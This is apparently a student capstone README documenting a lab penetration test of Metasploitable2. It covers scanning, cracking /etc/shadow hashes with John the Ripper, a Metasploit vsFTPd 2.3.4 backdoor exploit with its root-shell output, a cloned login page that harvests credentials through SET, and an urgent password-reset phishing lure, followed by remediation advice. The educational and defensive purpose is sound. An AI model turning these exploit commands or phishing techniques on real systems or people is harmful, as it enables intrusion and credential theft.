# 🔐 Internal Security Assessment of Metasploitable2

> **Course:** ParoCyber – Ethical Hacking Capstone Project
> **Environment:** Kali Linux (Attacker) → Metasploitable2 (Target)
> **Target IP:** `192.168.56.101` | **Attacker IP:** `192.168.56.102`
> 

---

## 📋 Overview

This repository contains the full documentation of an internal penetration test conducted against a **Metasploitable2** Linux server in a controlled lab environment. The assessment was carried out as part of the **ParoCyber Ethical Hacking Capstone Project**, simulating a real-world internal security engagement.

The goal was to answer five key questions posed by the client:

1. What information can attackers discover about the system?
2. Are passwords secure?
3. What vulnerabilities exist on the server?
4. How vulnerable are employees to phishing attacks?
5. What security improvements should be implemented?

---

## ⚠️ Disclaimer

> This assessment was conducted **strictly within a controlled lab environment** on an assigned virtual machine. All findings are for **educational purposes only**. Do not attempt to replicate these techniques on systems you do not own or have explicit written permission to test. Unauthorised penetration testing is illegal.

---

## 🧰 Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning & service enumeration |
| `arp-scan` / `netdiscover` | Network host discovery |
| `dirb` | Web directory enumeration |
| `John the Ripper` | Password hash cracking |
| `Metasploit Framework` | Vulnerability exploitation |
| `Social-Engineer Toolkit (SET)` | Phishing & credential harvesting simulation |
| `ssh` / `ftp` / `telnet` | Service access & enumeration |

---


```

---

## 📌 Assessment Phases

### Phase 1 — Information Gathering & Enumeration

- Identified target IP (`192.168.56.101`) and network range (`192.168.56.0/24`) using `arp-scan` and `netdiscover`
- Ran a full Nmap scan (`-sV -sC -O -p-`) revealing **30+ open TCP ports**
- Enumerated web directories using DIRB, discovering:
  - `/dvwa/` — Damn Vulnerable Web App
  - `/phpMyAdmin/` — Database admin panel (publicly accessible)
  - `/phpinfo.php` — PHP configuration exposed
  - `/twiki/` — TWiki installation
  - `/dav/` — WebDAV with directory listing enabled

**Key Finding:** The server's attack surface was extremely large, with legacy services, database interfaces, and admin panels all exposed to the network.

---

### Phase 2 — Password Security Assessment

- Accessed `/etc/passwd` and `/etc/shadow` via SSH
- Combined files using `unshadow` and cracked hashes with **John the Ripper** + `rockyou.txt`
- **3 out of 7 hashes cracked:**

| Username | Password | Strength |
|----------|----------|----------|
| `sys` | `batman` | ❌ Very Weak |
| `klog` | `123456789` | ❌ Very Weak |
| `service` | `service` | ❌ Very Weak |

- Password hashing algorithm: **MD5crypt ($1$)** — considered insecure by modern standards
- Telnet banner explicitly advertised default credentials: `msfadmin/msfadmin`

---

### Phase 3 — Vulnerability Assessment

Identified **20 vulnerabilities** ranging from Critical to Medium severity.

#### 🔴 Critical Findings

| Vulnerability | CVE | Impact |
|---------------|-----|--------|
| vsFTPd 2.3.4 Backdoor | CVE-2011-2523 | Remote root shell via Metasploit |
| Bindshell on Port 1524 | N/A | Pre-installed root backdoor |
| Default Telnet credentials in banner | N/A | Instant unauthorised access |
| r-services open (512–514) | N/A | Legacy remote access, no auth |

#### 🟠 High Findings

- Anonymous FTP login permitted
- OpenSSH 4.7p1 (end-of-life, multiple CVEs)
- Apache 2.2.8 & Tomcat 5.5 (end-of-life)
- Samba 3.0.20 with message signing disabled
- VNC protocol 3.3 exposed (port 5900)
- phpMyAdmin publicly accessible
- MySQL exposed on port 3306 without network restrictions
- distccd exposed on port 3632 (remote code execution risk)

#### Exploitation Demo — vsFTPd 2.3.4 Backdoor

```
msf > use exploit/unix/ftp/vsftpd_234_backdoor
msf exploit(vsftpd_234_backdoor) > set RHOSTS 192.168.56.101
msf exploit(vsftpd_234_backdoor) > run

[+] 192.168.56.101:21 - Backdoor service has been spawned
[+] 192.168.56.101:21 - UID: uid=0(root) gid=0(root)
[*] Found shell. Command shell session 1 opened.

whoami
root
hostname
metasploitable
```

---

### Phase 4 — Social Engineering Awareness Assessment

A phishing simulation was conducted using the **Social-Engineer Toolkit (SET) v8.0.3**.

**Attack Vector:** Credential Harvester — Website Cloning

1. The DVWA login page (`http://192.168.56.101/dvwa/login.php`) was cloned using SET's Site Cloner
2. Victims directed to the attacker's IP saw a pixel-perfect replica of the login page
3. Upon submitting credentials, SET intercepted and displayed them in plaintext:

```
[*] WE GOT A HIT! Printing the output:
POSSIBLE USERNAME FIELD FOUND: username=admin
POSSIBLE PASSWORD FIELD FOUND: password=francais
POSSIBLE USERNAME FIELD FOUND: Login=Login
[*] WHEN YOU'RE FINISHED, HIT CONTROL-C TO GENERATE A REPORT.
```

**Phishing Email Simulation:** A spoofed email was crafted with subject *"URGENT — Mandatory Password Reset Required"*, impersonating the company's IT Security Team and linking to the cloned page.

**Why it works:**
- Urgency and fear tactics ("account lockout in 24 hours")
- Trusted sender name (IT Security Team)
- Visually identical login page

---

### Phase 5 — Risk Analysis & Recommendations

#### Risk Matrix Summary

| Risk | Impact | Likelihood | Rating |
|------|--------|-----------|--------|
| vsFTPd 2.3.4 Backdoor | Critical | Very High | 🔴 CRITICAL |
| Bindshell on Port 1524 | Critical | Very High | 🔴 CRITICAL |
| Default Credentials Exposed | Critical | Very High | 🔴 CRITICAL |
| Weak Passwords | High | Very High | 🔴 CRITICAL |
| Anonymous FTP Access | High | Very High | 🟠 HIGH |
| Outdated Software Stack | High | High | 🟠 HIGH |
| Employee Phishing Susceptibility | High | High | 🟠 HIGH |
| NFS / phpMyAdmin Exposed | Medium | Medium | 🟡 MEDIUM |

#### Top 10 Recommendations

1. **Patch or remove vsFTPd 2.3.4** and disable anonymous FTP
2. **Disable Telnet and all r-services** — use SSH exclusively
3. **Close port 1524** and audit the system for backdoors
4. **Change all default credentials** across all services and web apps
5. **Upgrade password hashing** to bcrypt or SHA-512; enforce strong password policy
6. **Patch all outdated software** — OS, Apache, SSH, Samba, MySQL, Tomcat
7. **Restrict database services** to localhost; enforce authentication
8. **Implement a host-based firewall** — expose only required ports
9. **Deploy MFA and email security** (SPF, DKIM, DMARC)
10. **Conduct regular security awareness training** and quarterly vulnerability scans

---

## 📄 Full Report

The complete penetration test report (including all screenshots, vulnerability tables, risk matrix, and remediation roadmap) is available in the `/documents/` directory.

---

## 🏷️ Tags

`ethical-hacking` `penetration-testing` `metasploitable2` `kali-linux` `nmap` `metasploit` `john-the-ripper` `social-engineering` `cybersecurity` `infosec` `ctf` `parocyber`

---

*This project was completed as part of the ParoCyber Ethical Hacking course. All testing was performed in a sandboxed lab environment with no external systems targeted.*
